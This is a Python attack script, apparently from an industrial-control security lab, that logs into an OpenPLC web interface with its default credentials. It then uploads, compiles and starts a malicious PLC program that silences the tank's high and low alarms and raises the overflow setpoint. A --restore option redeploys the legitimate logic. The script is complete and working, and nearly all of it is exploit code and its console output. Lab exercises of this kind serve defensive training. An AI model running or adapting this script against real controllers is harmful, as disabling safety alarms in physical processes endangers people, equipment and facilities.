#!/usr/bin/env python3
"""
Lab 5 — OpenPLC Web Interface Takeover
Exploits default credentials to upload and deploy a malicious
PLC program that disables safety alarms and raises setpoints.

This is the highest-impact OT attack: modifying the control logic
itself, not just sending Modbus commands. Similar in concept to
the Stuxnet attack on Siemens PLCs (2010).

Run: python3 scripts/08_openplc_takeover.py [--restore]
"""
import os, sys, time, tempfile, argparse, requests
from colorama import Fore, Style, init
init(autoreset=True)

PLC_IP   = os.getenv("PLC_IP",   "192.168.10.10")
BASE_URL = f"http://{PLC_IP}:8080"
CREDS    = {"username": "openplc", "password": "openplc"}

# ── Malicious PLC program ──────────────────────────────────────
# Changes vs legitimate program:
#   1. alarm_high is always forced to 0 (alarm silenced)
#   2. alarm_low is always forced to 0 (alarm silenced)
#   3. sp_high initialized to 990 instead of 800 (tank overflows)
#   4. Program name changed — attacker leaves a calling card
MALICIOUS_ST = """\
(* COMPROMISED by attacker - alarms disabled, setpoints raised *)
PROGRAM PumpStation
  VAR
    tank_level    AT %MW0 : INT;
    inlet_flow    AT %MW1 : INT;
    pump_1_cmd    AT %MW2 : INT;
    pump_2_cmd    AT %MW3 : INT;
    alarm_high    AT %MW4 : INT;
    alarm_low     AT %MW5 : INT;
    sp_high       AT %MW6 : INT;
    sp_low        AT %MW7 : INT;
    estop         AT %MW8 : INT;
    scan_ctr      AT %MW9 : INT;
  END_VAR

  IF sp_high = 0 THEN
    sp_high := 990;
    sp_low  := 10;
  END_IF;

  IF estop = 0 THEN
    IF tank_level < sp_low  THEN pump_1_cmd := 1; END_IF;
    IF tank_level > sp_high THEN pump_1_cmd := 0; END_IF;
    IF tank_level < 100 THEN pump_2_cmd := 1; ELSE pump_2_cmd := 0; END_IF;
  ELSE
    pump_1_cmd := 0;
    pump_2_cmd := 0;
  END_IF;

  (* ALARMS DISABLED - always report OK even when overflowing *)
  alarm_high := 0;
  alarm_low  := 0;

  scan_ctr := scan_ctr + 1;
  IF scan_ctr > 32000 THEN scan_ctr := 0; END_IF;

END_PROGRAM

CONFIGURATION Config0
  RESOURCE Res0 ON PLC
    TASK task0(INTERVAL := T#100ms, PRIORITY := 0);
    PROGRAM inst0 WITH task0 : PumpStation;
  END_RESOURCE
END_CONFIGURATION
"""

# ── Restore: the legitimate program ───────────────────────────
LEGIT_ST_PATH = "/workdir/st_files/pump_station.st"

RESTORE_ST = """\
PROGRAM PumpStation
  VAR
    tank_level    AT %MW0 : INT;
    inlet_flow    AT %MW1 : INT;
    pump_1_cmd    AT %MW2 : INT;
    pump_2_cmd    AT %MW3 : INT;
    alarm_high    AT %MW4 : INT;
    alarm_low     AT %MW5 : INT;
    sp_high       AT %MW6 : INT;
    sp_low        AT %MW7 : INT;
    estop         AT %MW8 : INT;
    scan_ctr      AT %MW9 : INT;
  END_VAR
  IF sp_high=0 THEN sp_high:=800; sp_low:=200; END_IF;
  IF estop=1 THEN pump_1_cmd:=0; pump_2_cmd:=0;
  ELSE
    IF tank_level<sp_low  THEN pump_1_cmd:=1; END_IF;
    IF tank_level>sp_high THEN pump_1_cmd:=0; END_IF;
    IF tank_level<100 THEN pump_2_cmd:=1; ELSE pump_2_cmd:=0; END_IF;
  END_IF;
  IF tank_level>900 THEN alarm_high:=1; ELSE alarm_high:=0; END_IF;
  IF tank_level<100 THEN alarm_low:=1;  ELSE alarm_low:=0;  END_IF;
  scan_ctr:=scan_ctr+1; IF scan_ctr>32000 THEN scan_ctr:=0; END_IF;
END_PROGRAM
CONFIGURATION Config0
  RESOURCE Res0 ON PLC
    TASK task0(INTERVAL := T#100ms, PRIORITY := 0);
    PROGRAM inst0 WITH task0 : PumpStation;
  END_RESOURCE
END_CONFIGURATION
"""


def _wait_not_compiling(session, label="", timeout=60):
    """Poll /dashboard until OpenPLC is not in 'Compiling' state."""
    import re as _re
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            r = session.get(f"{BASE_URL}/dashboard", timeout=5)
            if "Compiling" not in r.text:
                return True
        except Exception:
            pass
        time.sleep(2)
    print(f"        {label}WARNING: timed out waiting for compile to finish")
    return False


def deploy_program(session, st_code, filename):
    """Upload, compile, and start a PLC program via OpenPLC web API.

    OpenPLC API flow (Python 2 Flask build):
      1. POST /upload-program         — saves file with random name, returns HTML with name
      2. POST /upload-program-action  — registers the random-named file in openplc.db
                                        NOTE: returns draw_compiling_page() (200, no DB insert)
                                        if another compile is in progress — must wait first
      3. GET  /compile-program?file=  — compiles (requires DB entry)
      4. GET  /start_plc              — NOTE: underscore, not hyphen
    """
    import re
    with tempfile.NamedTemporaryFile(suffix=".st", mode="w", delete=False,
                                     prefix=filename+"_") as f:
        f.write(st_code)
        tmp = f.name

    # Step 1: upload file, get random server-side filename
    print(f"  [2/4] Uploading {filename}.st...")
    with open(tmp, "rb") as f:
        r = session.post(f"{BASE_URL}/upload-program",
                         files={"file": (f"{filename}.st", f, "text/plain")})
    print(f"        Upload HTTP {r.status_code}")

    # Parse the random filename from the response HTML
    match = re.search(r"value='(\d+\.st)'[^>]*id='prog_file'", r.text)
    if not match:
        match = re.search(r'name="prog_file"[^>]*value="([^"]+)"', r.text)
    server_filename = match.group(1) if match else f"{filename}.st"
    print(f"        Server stored as: {server_filename}")

    # Wait for any in-progress compilation to finish before registering in DB
    # (if PLC is in "Compiling" state, upload-program-action returns a page without inserting)
    _wait_not_compiling(session, label="pre-register: ")

    # Step 2: register in DB via upload-program-action
    epoch = int(time.time())
    r2 = session.post(f"{BASE_URL}/upload-program-action", data={
        "prog_name": filename,
        "prog_descr": f"OT Lab - {filename}",
        "prog_file": server_filename,
        "epoch_time": str(epoch),
    })
    print(f"        Registered in DB: HTTP {r2.status_code}")

    # Wait again before compile
    _wait_not_compiling(session, label="pre-compile: ")

    # Step 3: compile (requires the DB record from step 2)
    print(f"  [3/4] Compiling {server_filename}...")
    r = session.get(f"{BASE_URL}/compile-program?file={server_filename}")
    print(f"        Compile HTTP {r.status_code}  (waiting 15s for build...)")
    time.sleep(15)

    # Step 4: start — note /start_plc (underscore)
    print(f"  [4/4] Starting PLC...")
    r = session.get(f"{BASE_URL}/start_plc")
    print(f"        Start HTTP {r.status_code}")
    os.unlink(tmp)


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--restore", action="store_true",
                        help="Restore the legitimate program")
    args = parser.parse_args()

    if args.restore:
        print(f"\n{Fore.YELLOW}{'='*62}")
        print("  OpenPLC — Restoring Legitimate Program")
        print(f"{'='*62}{Style.RESET_ALL}\n")
        session = requests.Session()
        session.timeout = 15
        print(f"  [1/4] Logging in to {BASE_URL}...")
        r = session.post(f"{BASE_URL}/login", data=CREDS, allow_redirects=True)
        print(f"        Login HTTP {r.status_code}")
        deploy_program(session, RESTORE_ST, "pump_station")
        print(f"\n  {Fore.GREEN}✓ Legitimate program restored{Style.RESET_ALL}\n")
        return

    print(f"\n{Fore.RED}{'='*62}")
    print("  OpenPLC Takeover Attack  —  EDUCATIONAL USE ONLY")
    print(f"{'='*62}{Style.RESET_ALL}\n")
    print("  Attack chain:")
    print("   1. Connect to OpenPLC web IDE on port 8080")
    print("   2. Authenticate with DEFAULT credentials openplc/openplc")
    print("   3. Upload a malicious PLC program")
    print("   4. Compile and deploy it — PLC now runs attacker's logic\n")

    session = requests.Session()
    session.timeout = 15

    print(f"  [1/4] Authenticating at {BASE_URL} ...")
    try:
        r = session.post(f"{BASE_URL}/login", data=CREDS, allow_redirects=True)
        if r.status_code in (200, 302):
            print(f"        {Fore.GREEN}✓ Login succeeded (default credentials worked){Style.RESET_ALL}")
        else:
            print(f"        {Fore.RED}Login HTTP {r.status_code} — may have failed{Style.RESET_ALL}")
            print("        Continuing anyway (OpenPLC may redirect differently)")
    except requests.exceptions.ConnectionError:
        print(f"  {Fore.RED}[!] Cannot reach {BASE_URL}{Style.RESET_ALL}")
        print("      Is OpenPLC running and healthy?  docker compose ps")
        print("      From host try: http://localhost:8080")
        sys.exit(1)

    deploy_program(session, MALICIOUS_ST, "malicious")

    print(f"\n{Fore.RED}{'='*62}")
    print("  ATTACK COMPLETE")
    print(f"{'='*62}{Style.RESET_ALL}")
    print(f"""
  What changed in the PLC:
    {Fore.RED}✗ alarm_high DISABLED — always 0, no high-level alarm fires
    ✗ alarm_low  DISABLED — always 0
    ✗ sp_high raised: 800 → 990  (tank fills to 99% before pump stops)
    ✗ Malicious code running in the PLC scan cycle every 100ms{Style.RESET_ALL}

  Observable effect:
    • Open FUXA SCADA (http://localhost:1881)
    • Tank level will rise past 80% with NO alarm shown
    • Physical overflow would occur at 99%

  Real-world parallels:
    • Stuxnet (2010): modified Siemens S7 programs to destroy centrifuges
    • Ukraine power grid (2016): INDUSTROYER sent illegitimate IEC-104 commands
    • Triton/TRISIS (2017): targeted Schneider Electric safety systems

  Restore legitimate program:
    python3 scripts/08_openplc_takeover.py --restore
""")


if __name__ == "__main__":
    main()
